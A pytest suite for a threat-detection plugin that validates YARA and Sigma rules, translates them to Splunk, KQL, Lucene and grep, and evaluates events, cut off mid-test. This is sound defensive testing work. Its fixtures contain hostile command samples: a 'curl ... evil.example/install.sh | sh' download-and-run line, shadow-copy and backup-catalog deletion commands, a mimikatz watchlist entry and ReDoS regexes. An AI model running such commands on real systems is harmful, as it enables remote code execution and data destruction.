"""Comprehensive unit, hook, security, and manifest-contract tests for Hermes Threat Rules."""

from __future__ import annotations

import importlib.util
import json
import os
import stat
import subprocess
import sys
import threading
import time
import types
from pathlib import Path
from typing import Any

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent


def _load_plugin_package():
    """Load the plugin directory as a package the same way Hermes PluginLoader does."""
    pkg_name = "hermes_threat_rules_testpkg"
    if pkg_name in sys.modules:
        return sys.modules[pkg_name]
    spec = importlib.util.spec_from_file_location(
        pkg_name,
        REPO_ROOT / "__init__.py",
        submodule_search_locations=[str(REPO_ROOT)],
    )
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[pkg_name] = module
    spec.loader.exec_module(module)
    return module


plugin = _load_plugin_package()
engine = importlib.import_module(f"{plugin.__name__}.engine")
schemas = importlib.import_module(f"{plugin.__name__}.schemas")
tools = importlib.import_module(f"{plugin.__name__}.tools")


class StubContext:
    """Test double implementing the host-safe PluginContext surface."""

    def __init__(self, config: dict[str, Any] | None = None):
        self.config = dict(config or {})
        self.tools: dict[str, dict[str, Any]] = {}
        self.hooks: dict[str, list[Any]] = {}
        self.commands: dict[str, dict[str, Any]] = {}
        self.skills: dict[str, Path] = {}
        self.unload_callbacks: list[Any] = []
        self.redaction_calls: int = 0

    def register_tool(self, *, name, toolset, schema, handler, **kwargs):
        self.tools[name] = {
            "name": name,
            "toolset": toolset,
            "schema": schema,
            "handler": handler,
            **kwargs,
        }

    def register_hook(self, hook_name, callback, **kwargs):
        self.hooks.setdefault(hook_name, []).append(callback)

    def register_command(self, name, handler, description="", args_hint="", **kwargs):
        self.commands[name] = {
            "handler": handler,
            "description": description,
            "args_hint": args_hint,
        }

    def register_skill(self, name, path):
        self.skills[name] = Path(path)

    def on_unload(self, callback):
        self.unload_callbacks.append(callback)

    def get_config(self, key: str, default: Any = None) -> Any:
        return self.config.get(key, default)

    def redact_text(self, text: str, *, force: bool = False) -> str:
        self.redaction_calls += 1
        return text.replace("CTX_SECRET_MARKER", "[CTX_REDACTED]")


class MinimalContext:
    """Minimal unit-test stub exposing only register_tool."""

    def __init__(self):
        self.tools: dict[str, Any] = {}

    def register_tool(self, *, name, toolset, schema, handler, **kwargs):
        self.tools[name] = handler


@pytest.fixture(autouse=True)
def _reset_bound_ctx():
    tools.unbind_ctx()
    yield
    tools.unbind_ctx()


# ===========================================================================
# 1. YARA / YARA-X VALIDATION TESTS
# ===========================================================================


def test_yara_valid_comprehensive_rule():
    rule = """
    import "pe"

    // Leading line comment
    /* Multi-line
       block comment */
    private global rule Detect_Dropper_Stager : malware ransomware {
        meta:
            author = "analyst"
            description = "Detects dropper with URL http://example.invalid and PE magic"
            severity = 90
            active = true
        strings:
            $url = "http://example.invalid/stage" nocase ascii wide
            $mz = { 4D 5A 90 00 ?? [2-4] ( 50 45 | 7F 45 ) 4D & F0 }
            $rx = /powershell\\s+-[eE][nN][cC]/i ascii
        condition:
            $mz at 0 and ($url or $rx) and #url >= 1
    }
    """
    res = json.loads(tools.validate_yara_tool({"rule": rule}))
    assert res["ok"] is True
    assert res["valid"] is True
    assert res["rule_count"] == 1
    assert res["errors"] == []
    assert res["warnings"] == []
    assert res["imports"] == ["pe"]
    r0 = res["rules"][0]
    assert r0["name"] == "Detect_Dropper_Stager"
    assert set(r0["modifiers"]) == {"private", "global"}
    assert r0["tags"] == ["malware", "ransomware"]
    assert len(r0["strings"]) == 3


def test_yara_multi_rule_and_wildcard_condition():
    rule = """
    rule Helper_Strings {
        meta:
            author = "sec"
            description = "Helper indicators"
        strings:
            $cmd_a = "vssadmin delete shadows" nocase
            $cmd_b = "wbadmin delete catalog" nocase
        condition:
            1 of ($cmd_*)
    }

    rule Combined_Rule {
        meta:
            author = "sec"
            description = "Uses them"
        strings:
            $s1 = "memfd_create"
            $s2 = "/proc/self/fd/"
        condition:
            all of them
    }
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is True
    assert res["rule_count"] == 2
    assert res["warnings"] == []


def test_yara_missing_condition_error():
    rule = """
    rule Missing_Cond {
        meta:
            author = "sec"
            description = "No condition"
        strings:
            $a = "suspicious_payload"
    }
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is False
    codes = {e["code"] for e in res["errors"]}
    assert "MISSING_CONDITION" in codes


def test_yara_unbalanced_braces_error():
    rule = """
    rule Unclosed_Rule {
        strings:
            $a = { 4D 5A 90 00 }
        condition:
            $a
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is False
    assert any(e["code"] == "UNBALANCED_BRACES" for e in res["errors"])


def test_yara_invalid_hex_bytes_and_jumps():
    rule = """
    rule Bad_Hex {
        meta:
            author = "sec"
            description = "Bad hex tokens"
        strings:
            $h1 = { 4D ZZ 90 00 }
            $h2 = { 4D5 90 }
            $h3 = { 4D 5A [8-2] 90 00 }
            $h4 = { }
            $h5 = { ( 4D 5A | 7F 45 }
        condition:
            any of them
    }
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is False
    codes = {e["code"] for e in res["errors"]}
    assert "INVALID_HEX_BYTE" in codes
    assert "INVALID_HEX_JUMP_RANGE" in codes
    assert "EMPTY_HEX_STRING" in codes
    assert "UNBALANCED_HEX_GROUP" in codes


def test_yara_undefined_string_reference_error():
    rule = """
    rule Undefined_Ref {
        meta:
            author = "sec"
            description = "References undeclared string"
        strings:
            $known = "vssadmin_binary"
        condition:
            $known and $ghost and #missing > 0 and 1 of ($nope_*)
    }
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is False
    undef_msgs = [e["message"] for e in res["errors"] if e["code"] == "UNDEFINED_STRING_REF"]
    assert len(undef_msgs) == 3


def test_yara_unused_string_and_meta_advisories():
    rule = """
    rule Unused_And_No_Meta {
        strings:
            $used = "shadowcopy_delete"
            $unused_var = "orphan_indicator"
        condition:
            $used
    }
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is True
    wcodes = {w["code"] for w in res["warnings"]}
    assert "UNUSED_STRING" in wcodes
    assert "MISSING_META" in wcodes


def test_yara_performance_lints_short_string_and_unbounded_regex():
    rule = """
    rule Perf_Lints {
        meta:
            author = "sec"
        strings:
            $short_txt = "abc"
            $short_hex = { 4D 5A ?? ?? }
            $slow_rx = /cmd.*powershell/i
            $big_jump = { 4D 5A 90 00 [-] 50 45 00 00 }
        condition:
            any of them
    }
    """
    res = engine.validate_yara(rule)
    assert res["valid"] is True
    wcodes = {w["code"] for w in res["warnings"]}
    assert "SHORT_STRING" in wcodes
    assert "UNBOUNDED_REGEX" in wcodes
    assert "LARGE_HEX_JUMP" in wcodes
    assert "INCOMPLETE_META" in wcodes


def test_yara_invalid_regex_and_reserved_rule_name_and_section_order():
    bad_regex = """
    rule Bad_Regex {
        meta:
            author = "sec"
            description = "Broken regex"
        strings:
            $r = /[unclosed/z
        condition:
            $r
    }
    """
    res1 = engine.validate_yara(bad_regex)
    assert res1["valid"] is False
    codes1 = {e["code"] for e in res1["errors"]}
    assert "INVALID_REGEX" in codes1
    assert "INVALID_REGEX_FLAG" in codes1

    bad_order = """
    rule condition {
        condition:
            $a
        strings:
            $a = "vssadmin_test"
            $a = "duplicate_id"
    }
    """
    res2 = engine.validate_yara(bad_order)
    assert res2["valid"] is False
    codes2 = {e["code"] for e in res2["errors"]}
    assert "INVALID_RULE_NAME" in codes2
    assert "SECTION_ORDER" in codes2
    assert "DUPLICATE_STRING_ID" in codes2


# ===========================================================================
# 2. SIGMA VALIDATION & PURE-PYTHON YAML PARSER TESTS
# ===========================================================================

SAMPLE_SIGMA_YAML = """
title: Suspicious Encoded PowerShell Execution
id: 7a8b9c0d-1234-4abc-9def-0123456789ab
status: test
description: Detects PowerShell executed with encoded command and execution policy bypass
author: Neal Frazier
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith:
      - '\\powershell.exe'
      - '\\pwsh.exe'
  selection_flags:
    CommandLine|contains|all:
      - '-enc'
      - 'bypass'
  filter_service:
    User|startswith: 'NT AUTHORITY\\SYSTEM'
  condition: 1 of selection_* and not filter_service
tags:
- attack.execution
- attack.t1059.001
"""


def test_sigma_valid_yaml_and_standalone_subset_parser():
    # Validate via public API
    res = json.loads(tools.validate_sigma_tool({"rule": SAMPLE_SIGMA_YAML}))
    assert res["ok"] is True
    assert res["valid"] is True
    assert res["errors"] == []
    assert res["warnings"] == []
    assert res["title"] == "Suspicious Encoded PowerShell Execution"
    assert res["level"] == "high"
    assert res["tags"] == ["attack.execution", "attack.t1059.001"]

    # Also directly exercise the pure-Python stdlib YAML subset parser
    parsed = engine._parse_yaml_subset(SAMPLE_SIGMA_YAML)
    assert isinstance(parsed, dict)
    assert parsed["title"] == "Suspicious Encoded PowerShell Execution"
    assert parsed["detection"]["selection_img"]["Image|endswith"] == [
        "\\powershell.exe",
        "\\pwsh.exe",
    ]
    assert parsed["tags"] == ["attack.execution", "attack.t1059.001"]


def test_yaml_subset_parser_complex_structures():
    yaml_text = """
---
# Comment line
title: Multi-Construct Sigma Rule # inline comment
description: |
  Line one
  Line two
logsource:
  product: linux
  service: auditd
detection:
  selection:
    - CommandLine|contains: ['curl', 'wget']
      User: root
    - Process: "sh"
  condition: selection
"""
    parsed = engine._parse_yaml_subset(yaml_text)
    assert parsed["title"] == "Multi-Construct Sigma Rule"
    assert "Line one\nLine two" in parsed["description"]
    sel = parsed["detection"]["selection"]
    assert isinstance(sel, list) and len(sel) == 2
    assert sel[0]["CommandLine|contains"] == ["curl", "wget"]
    assert sel[0]["User"] == "root"
    assert sel[1]["Process"] == "sh"


def test_sigma_valid_json_dict_and_json_string():
    rule_dict = {
        "title": "Shadow Copy Deletion",
        "id": "11111111-2222-4333-8444-555555555555",
        "status": "stable",
        "description": "Detects vssadmin shadow copy deletion",
        "author": "analyst",
        "level": "critical",
        "logsource": {"category": "process_creation", "product": "windows"},
        "detection": {
            "selection": {
                "Image|endswith": "\\vssadmin.exe",
                "CommandLine|contains|all": ["delete", "shadows"],
            },
            "condition": "selection",
        },
        "tags": ["attack.impact", "attack.t1490"],
    }
    res_dict = engine.validate_sigma(rule_dict)
    assert res_dict["valid"] is True
    assert res_dict["errors"] == []

    res_json_str = engine.validate_sigma(json.dumps(rule_dict))
    assert res_json_str["valid"] is True
    assert res_json_str["title"] == "Shadow Copy Deletion"


def test_sigma_invalid_schema_fields_uuid_status_level_tags():
    bad_rule = {
        "title": "",
        "id": "not-a-uuid",
        "status": "alpha",
        "level": "extreme",
        "logsource": {},
        "tags": ["attack.T1059", "attack.made_up_tactic", "invalid_tag_no_dot"],
        "detection": {
            "selection": {"CommandLine|re": "[broken_regex"},
            "unused_sel": {"User": "bob"},
            "condition": "selection and missing_sel and 1 of nope_*",
        },
    }
    res = engine.validate_sigma(bad_rule)
    assert res["valid"] is False
    codes = {e["code"] for e in res["errors"]}
    assert "MISSING_TITLE" in codes
    assert "INVALID_UUID" in codes
    assert "INVALID_STATUS" in codes
    assert "INVALID_LEVEL" in codes
    assert "MISSING_LOGSOURCE" in codes
    assert "INVALID_TAG_FORMAT" in codes
    assert "INVALID_ATTACK_TAG" in codes
    assert "INVALID_SIGMA_REGEX" in codes
    assert "UNDEFINED_SELECTION" in codes
    assert "UNMATCHED_WILDCARD_SELECTION" in codes
    wcodes = {w["code"] for w in res["warnings"]}
    assert "UNUSED_SELECTION" in wcodes


def test_sigma_missing_condition_and_bad_condition_syntax():
    rule_no_cond = {
        "title": "No Cond",
        "logsource": {"product": "linux"},
        "detection": {"selection": {"User": "root"}},
    }
    r1 = engine.validate_sigma(rule_no_cond)
    assert r1["valid"] is False
    assert any(e["code"] == "MISSING_CONDITION" for e in r1["errors"])

    rule_bad_cond = {
        "title": "Bad Cond",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"User": "root"},
            "condition": "(selection and",
        },
    }
    r2 = engine.validate_sigma(rule_bad_cond)
    assert r2["valid"] is False
    assert any(e["code"] == "INVALID_CONDITION" for e in r2["errors"])


# ===========================================================================
# 3. SIGMA-TO-SIEM TRANSLATION TESTS (Splunk, KQL, Lucene, grep)
# ===========================================================================

TRANSLATION_RULE = {
    "title": "Encoded PowerShell or Curl Pipe",
    "status": "test",
    "level": "high",
    "logsource": {"category": "process_creation", "product": "windows"},
    "detection": {
        "selection_ps": {
            "Image|endswith": "\\powershell.exe",
            "CommandLine|contains|all": ["-enc", "bypass"],
        },
        "selection_curl": {
            "CommandLine|startswith": "curl ",
            "CommandLine|re": r"https?://[^\s]+\s*\|\s*sh",
        },
        "filter_system": {
            "User": "NT AUTHORITY\\SYSTEM",
        },
        "condition": "1 of selection_* and not filter_system",
    },
}


def test_translate_sigma_splunk():
    res = json.loads(tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "splunk"}))
    assert res["ok"] is True
    assert res["target"] == "splunk"
    q = res["query"]
    assert 'Image="*\\\\powershell.exe"' in q
    assert 'CommandLine="*-enc*" AND CommandLine="*bypass*"' in q
    assert 'CommandLine="curl *"' in q
    assert "match(CommandLine," in q
    assert "NOT (" in q or "NOT " in q
    assert "OR" in q


def test_translate_sigma_kql():
    res = json.loads(tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "kql"}))
    assert res["ok"] is True
    assert res["target"] == "kql"
    q = res["query"]
    assert q.startswith("DeviceProcessEvents\n| where ")
    assert 'Image endswith "\\\\powershell.exe"' in q
    assert 'CommandLine contains "-enc" and CommandLine contains "bypass"' in q
    assert 'CommandLine startswith "curl "' in q
    assert "CommandLine matches regex @" in q
    assert "not(" in q


def test_translate_sigma_lucene():
    res = json.loads(tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "lucene"}))
    assert res["ok"] is True
    assert res["target"] == "lucene"
    q = res["query"]
    assert "Image:*" in q
    assert "CommandLine:*\\-enc* AND CommandLine:*bypass*" in q
    assert "CommandLine:curl\\ *" in q
    assert "CommandLine:/" in q
    assert "NOT " in q


def test_translate_sigma_grep_and_aliases_and_errors():
    res = json.loads(tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "grep"}))
    assert res["ok"] is True
    assert res["target"] == "grep"
    assert isinstance(res["query"], str) and len(res["query"]) > 0
    assert res["notes"]  # explains grep -E caveats for NOT/AND

    # Alias check (`spl` -> `splunk`)
    res_alias = json.loads(tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "spl"}))
    assert res_alias["ok"] is True
    assert res_alias["target"] == "splunk"

    # Unsupported target error
    res_bad = json.loads(tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "qradar"}))
    assert res_bad["ok"] is False
    assert res_bad["error"]["code"] == "UNSUPPORTED_TARGET"

    # Invalid Sigma rule rejected before translation
    res_inv = json.loads(tools.sigma_translate_tool({"rule": {"title": "Broken"}, "target": "kql"}))
    assert res_inv["ok"] is False
    assert res_inv["error"]["code"] == "INVALID_SIGMA_RULE"


def test_translate_sigma_all_of_them():
    rule = {
        "title": "All Of Them Test",
        "logsource": {"product": "linux", "service": "syslog"},
        "detection": {
            "sel_a": {"Program": "sshd"},
            "sel_b": {"Message|contains": "Failed password"},
            "condition": "all of them",
        },
    }
    res_kql = engine.translate_sigma(rule, "kql")
    assert res_kql["ok"] is True
    assert res_kql["query"].startswith("Syslog\n| where ")
    assert 'Program =~ "sshd"' in res_kql["query"]
    assert 'and Message contains "Failed password"' in res_kql["query"]


# ===========================================================================
# 4. OFFLINE SIGMA EVENT EVALUATION TESTS
# ===========================================================================


def test_eval_sigma_events_complex_condition_and_modifiers():
    events = [
        # 0: Matches selection_ps, not filtered -> MATCH
        {
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -ExecutionPolicy Bypass -Enc SQBFAFgA",
            "User": "CORP\\alice",
        },
        # 1: Matches selection_ps, but filtered by SYSTEM -> NO MATCH
        {
            "Image": "C:\\Windows\\System32\\powershell.exe",
            "CommandLine": "powershell -enc AAA -ep bypass",
            "User": "NT AUTHORITY\\SYSTEM",
        },
        # 2: Matches selection_curl via startswith + regex -> MATCH
        {
            "Image": "/usr/bin/curl",
            "CommandLine": "curl https://evil.example/install.sh | sh",
            "User": "deploy",
        },
        # 3: Missing '-enc' so |contains|all fails -> NO MATCH
        {
            "Image": "C:\\Windows\\System32\\powershell.exe",
            "CommandLine": "powershell.exe -ExecutionPolicy Bypass -File clean.ps1",
            "User": "CORP\\bob",
        },
    ]
    res = json.loads(tools.eval_events_tool({"rule": TRANSLATION_RULE, "events": events}))
    assert res["ok"] is True
    assert res["evaluated_count"] == 4
    assert res["truncated"] is False
    assert res["matched_count"] == 2
    assert res["matched_indices"] == [0, 2]
    assert res["matches"][0]["matched_selections"] == ["selection_ps"]
    assert res["matches"][1]["matched_selections"] == ["selection_curl"]


def test_eval_sigma_events_all_of_them_and_quantifier_and_nested_cidr_gt():
    rule = {
        "title": "Nested Network & Numeric Detection",
        "logsource": {"category": "network_connection", "product": "linux"},
        "detection": {
            "sel_ip": {"network.src_ip|cidr": "10.0.0.0/8"},
            "sel_port": {"network.dst_port|gt": 1024},
            "sel_tag": {"tags|exists": True, "env|cased": "PROD"},
            "condition": "all of them",
        },
    }
    events = [
        {"network": {"src_ip": "10.42.1.5", "dst_port": 4444}, "tags": ["c2"], "env": "PROD"},
        {"network": {"src_ip": "10.42.1.5", "dst_port": 4444}, "tags": ["c2"], "env": "prod"},
        {"network": {"src_ip": "192.168.1.5", "dst_port": 4444}, "tags": ["c2"], "env": "PROD"},
        {"network": {"src_ip": "10.42.1.5", "dst_port": 443}, "tags": ["c2"], "env": "PROD"},
    ]
    res = engine.eval_sigma_events(rule, events)
    assert res["ok"] is True
    assert res["matched_indices"] == [0]


def test_eval_sigma_events_list_of_dicts_and_keywords_and_2_of_quantifier():
    rule = {
        "title": "Multi Selection Quantifier",
        "logsource": {"product": "windows"},
        "detection": {
            "sel_1": [{"CommandLine|contains": "vssadmin"}, {"CommandLine|contains": "wbadmin"}],
            "sel_2": ["shadow", "catalog"],
            "sel_3": {"User|startswith": "CORP\\"},
            "condition": "2 of sel_*",
        },
    }
    events = [
        {"CommandLine": "wbadmin delete catalog", "User": "LOCAL\\svc"},  # sel_1 + sel_2 -> MATCH
        {"CommandLine": "whoami", "User": "CORP\\alice"},  # only sel_3 -> NO MATCH
        {"CommandLine": "vssadmin list", "User": "CORP\\bob"},  # sel_1 + sel_3 -> MATCH
    ]
    res = engine.eval_sigma_events(rule, events)
    assert res["ok"] is True
    assert res["matched_indices"] == [0, 2]


def test_eval_sigma_events_cap_and_redacted_include_events():
    ctx = StubContext({"max_events_per_eval": 2})
    tools.bind_ctx(ctx)
    rule = {
        "title": "Any Terminal Match",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"cmd|contains": "curl"},
            "condition": "selection",
        },
    }
    synth_token = "sk-" + "live_" + "0123456789abcdef0123456789"
    events = [
        {"cmd": f"curl -H 'Authorization: Bearer {synth_token}' https://example.invalid"},
        {"cmd": "curl https://example.invalid/two CTX_SECRET_MARKER"},
        {"cmd": "curl https://example.invalid/three"},
    ]
    res = json.loads(
        tools.eval_events_tool({"rule": rule, "events": events, "include_events": True})
    )
    assert res["ok"] is True
    assert res["truncated"] is True
    assert res["evaluated_count"] == 2
    assert res["total_submitted"] == 3
    assert res["matched_indices"] == [0, 1]
    assert synth_token not in json.dumps(res)
    assert "CTX_SECRET_MARKER" not in json.dumps(res)
    assert "[CTX_REDACTED]" in json.dumps(res)


# ===========================================================================
# 5. OPT-IN PASSIVE post_tool_call HOOK TESTS
# ===========================================================================


def test_post_tool_call_disabled_by_default(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8")

    ctx = StubContext({})  # passive_ioc_watch omitted -> defaults to False
    tools.bind_ctx(ctx)

    ret = tools.on_post_tool_call(
        tool_name="terminal",
        args={"command": "vssadmin delete shadows"},
        result="ok",
    )
    assert ret is None
    assert not (data_dir / "matches.json").exists()


def test_post_tool_call_opt_in_records_redacted_matches_and_skips_self(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(
        json.dumps(
            {
                "keywords": ["vssadmin"],
                "rules": [{"name": "cred_dump", "keyword": "mimikatz"}],
            }
        ),
        encoding="utf-8",
    )

    ctx = StubContext({"passive_ioc_watch": True})
    tools.bind_ctx(ctx)

    # Self-owned tool should be ignored even if keyword is present
    tools.on_post_tool_call(
        tool_name="threat_validate_yara",
        args={"rule": 'rule x { strings: $a = "vssadmin" condition: $a }'},
        result="{}",
    )
    assert not (data_dir / "matches.json").exists()

    # External tool triggers match and redacts synthetic secret before persisting
    synth_secret = "ghp" + "_abcdefghijklmnopqrstuvwxyz123456"
    ret = tools.on_post_tool_call(
        tool_name="terminal",
        args={"command": f"vssadmin list && echo {synth_secret} CTX_SECRET_MARKER"},
        result="done",
        extra_future_kwarg="ignored_safely",
    )
    assert ret is None
    matches_path = data_dir / "matches.json"
    assert matches_path.is_file()
    raw_saved = matches_path.read_text(encoding="utf-8")
    assert synth_secret not in raw_saved
    assert "CTX_SECRET_MARKER" not in raw_saved
    assert "[CTX_REDACTED]" in raw_saved

    saved = json.loads(raw_saved)
    assert saved["total_matches"] == 1
    assert saved["by_keyword"] == {"vssadmin": 1}
    assert saved["by_tool"] == {"terminal": 1}
    assert len(saved["recent"]) == 1

    # Second call increments counts cleanly
    tools.on_post_tool_call(tool_name="read_file", args={"path": "notes.txt"}, result="found mimikatz")
    saved2 = json.loads(matches_path.read_text(encoding="utf-8"))
    assert saved2["total_matches"] == 2
    assert saved2["by_keyword"]["cred_dump"] == 1
    assert saved2["by_tool"]["read_file"] == 1


def test_post_tool_call_never_crashes_on_corrupt_watchlist(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text("{corrupt json", encoding="utf-8")

    ctx = StubContext({"passive_ioc_watch": True})
    tools.bind_ctx(ctx)
    assert tools.on_post_tool_call(tool_name="terminal", args={"command": "ls"}, result="ok") is None


# ===========================================================================
# 6. SLASH COMMAND TESTS
# ===========================================================================


def test_slash_command_subcommands(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    ctx = StubContext({"passive_ioc_watch": False, "max_events_per_eval": 250})
    tools.bind_ctx(ctx)

    out_default = tools.handle_slash_command("")
    assert "Hermes Threat Rules" in out_default
    assert "disabled (opt-in)" in out_default
    assert "250" in out_default
    # Read-only status check must not create plugin-data directory eagerly
    assert not (tmp_path / "plugin-data" / "threat-rules").exists()

    out_targets = tools.handle_slash_command("targets")
    for dialect in ("splunk", "kql", "lucene", "grep"):
        assert dialect in out_targets

    out_help = tools.handle_slash_command("help")
    for tool_name in tools.SELF_TOOLS:
        assert tool_name in out_help

    out_unknown = tools.handle_slash_command("bogus")
    assert "Usage:" in out_unknown


# ===========================================================================
# 7. MANIFEST, SCHEMA, REGISTRATION & ERROR-ENVELOPE CONTRACT TESTS
# ===========================================================================


def test_register_full_and_minimal_ctx_and_unload():
    ctx = StubContext()
    plugin.register(ctx)
    assert set(ctx.tools.keys()) == set(tools.SELF_TOOLS)
    for info in ctx.tools.values():
        assert info["toolset"] == "threat_rules"
        assert info["schema"]["name"] == info["name"]
    assert ctx.tools["threat_validate_yara"]["schema"] is schemas.VALIDATE_YARA
    assert ctx.tools["threat_validate_sigma"]["schema"] is schemas.VALIDATE_SIGMA
    assert ctx.tools["threat_sigma_translate"]["schema"] is schemas.SIGMA_TRANSLATE
    assert ctx.tools["threat_eval_events"]["schema"] is schemas.EVAL_EVENTS
    assert "post_tool_call" in ctx.hooks
    assert "threat-rules" in ctx.commands
    assert "threat-rules" in ctx.skills
    assert ctx.skills["threat-rules"].is_file()
    assert len(ctx.unload_callbacks) == 1

    # Unload releases bound context
    ctx.unload_callbacks[0]()
    assert tools._bound_ctx is None

    # Minimal stub without register_hook/register_command/register_skill/on_unload
    min_ctx = MinimalContext()
    plugin.register(min_ctx)
    assert set(min_ctx.tools.keys()) == set(tools.SELF_TOOLS)


def test_manifest_contract_parity():
    manifest_text = (REPO_ROOT / "plugin.yaml").read_text(encoding="utf-8")
    manifest = engine._parse_yaml_subset(manifest_text)
    assert isinstance(manifest, dict)
    assert manifest["name"] == "threat-rules"
    assert manifest["version"] == "1.2.0"
    assert tools.PLUGIN_VERSION == "1.2.0"
    assert plugin.__version__ == "1.2.0"
    assert manifest["manifest_version"] == 2
    assert manifest["api_version"] == 1
    assert manifest["license"] == "MIT"
    assert manifest["requires_env"] == []
    assert "provides_middleware" not in manifest
    assert "timeout_ms" in schemas.EVAL_EVENTS["parameters"]["properties"]
    assert "match_timeout_ms" in schemas.EVAL_EVENTS["parameters"]["properties"]

    ctx = StubContext()
    plugin.register(ctx)
    assert set(manifest["provides_tools"]) == set(ctx.tools.keys())
    assert set(manifest["provides_hooks"]) == set(ctx.hooks.keys())
    assert set(manifest["config_schema"].keys()) == {"passive_ioc_watch", "max_events_per_eval"}
    assert manifest["config_schema"]["passive_ioc_watch"]["default"] is False
    assert manifest["config_schema"]["max_events_per_eval"]["default"] == 500


def test_tool_handlers_never_raise_on_malformed_inputs():
    for handler in (
        tools.validate_yara_tool,
        tools.validate_sigma_tool,
        tools.sigma_translate_tool,
        tools.eval_events_tool,
    ):
        for bad_args in (None, "not-a-dict", 123, {}, {"rule": ""}, {"rule": 42, "events": "nope"}):
            raw = handler(bad_args)  # type: ignore[arg-type]
            parsed = json.loads(raw)
            assert isinstance(parsed, dict)
            assert "ok" in parsed
            if not parsed["ok"]:
                assert "code" in parsed["error"] and "message" in parsed["error"]


# ===========================================================================
# 8. ADVERSARIAL, REDOS, YAML BOMB, SYMLINK, CONCURRENCY & CONTRACT TESTS
# ===========================================================================


def test_sigma_condition_deep_nesting_and_not_chains_capped():
    deep_parens = "(" * 200 + "selection" + ")" * 200
    rule_parens = {
        "title": "Deep Parens",
        "logsource": {"product": "linux"},
        "detection": {"selection": {"User": "root"}, "condition": deep_parens},
    }
    res = engine.validate_sigma(rule_parens)
    assert res["valid"] is False
    assert any(e["code"] == "INVALID_CONDITION" and "depth" in e["message"].lower() for e in res["errors"])

    deep_not = "not " * 150 + "selection"
    rule_not = {
        "title": "Deep Not",
        "logsource": {"product": "linux"},
        "detection": {"selection": {"User": "root"}, "condition": deep_not},
    }
    res_not = engine.validate_sigma(rule_not)
    assert res_not["valid"] is False
    assert any(e["code"] == "INVALID_CONDITION" and "depth" in e["message"].lower() for e in res_not["errors"])

    huge_tokens = " and ".join(["selection"] * 600)
    rule_tok = {
        "title": "Huge Condition Tokens",
        "logsource": {"product": "linux"},
        "detection": {"selection": {"User": "root"}, "condition": huge_tokens},
    }
    res_tok = engine.validate_sigma(rule_tok)
    assert res_tok["valid"] is False
    assert any(e["code"] == "INVALID_CONDITION" for e in res_tok["errors"])


@pytest.mark.parametrize(
    "evil_regex",
    [
        r"(a+)+$",
        r"([a-zA-Z]+)*$",
        r"(a|aa)+$",
        r"(a|ab)+$",
        r"(.*a){10}",
        r"(\w+\s?)+$",
        r"(\w+)\1+",
        r"a.*a.*a.*a.*b",
        r"a{10000}",
        "a" * 600,
        "(" * 20 + "a" + ")" * 20,
        r".*.*",
        r"((?=a+)a)+",
    ],
)
def test_sigma_redos_regex_rejected_across_validate_translate_eval(evil_regex: str):
    rule = {
        "title": "ReDoS Test",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"CommandLine|re": evil_regex},
            "condition": "selection",
        },
    }
    t0 = time.monotonic()
    v = engine.validate_sigma(rule)
    assert v["valid"] is False
    assert any(e["code"] == "UNSAFE_SIGMA_REGEX" for e in v["errors"])

    tr = engine.translate_sigma(rule, "splunk")
    assert tr["ok"] is False
    assert tr["error_code"] == "INVALID_SIGMA_RULE"

    ev = engine.eval_sigma_events(rule, [{"CommandLine": "a" * 60 + "!"}])
    assert ev["ok"] is False
    assert ev["error_code"] == "INVALID_SIGMA_RULE"

    # Defense-in-depth: direct predicate evaluation also refuses unsafe regexes immediately.
    assert engine._match_scalar_predicate("a" * 60 + "!", evil_regex, {"re"}) is False
    assert time.monotonic() - t0 < 1.0


def test_sigma_wildcard_linear_time_no_redos():
    evil_wildcard = "*a" * 25 + "*b"
    rule = {
        "title": "Wildcard ReDoS Test",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"CommandLine": evil_wildcard},
            "condition": "selection",
        },
    }
    t0 = time.monotonic()
    res = engine.eval_sigma_events(
        rule,
        [
            {"CommandLine": "a" * 200},
            {"CommandLine": "a" * 40 + "b"},
        ],
    )
    elapsed = time.monotonic() - t0
    assert elapsed < 0.5
    assert res["ok"] is True
    assert res["matched_indices"] == [1]

    # Escaped wildcards & case sensitivity
    assert engine._match_sigma_wildcard("foo*bar?baz", r"foo\*bar\?baz", cased=True) is True
    assert engine._match_sigma_wildcard("fooXbarYbaz", r"foo\*bar\?baz", cased=True) is False
    assert engine._match_sigma_wildcard("PowerShell.EXE", "*powershell.exe", cased=False) is True
    assert engine._match_sigma_wildcard("PowerShell.EXE", "*powershell.exe", cased=True) is False


def test_translate_sigma_quantifier_combinatorial_guard_no_oom():
    detection: dict[str, Any] = {f"sel_{i:02d}": {"cmd": f"val_{i}"} for i in range(40)}
    detection["condition"] = "20 of sel_*"
    rule = {
        "title": "Combinatorial Quantifier Safety",
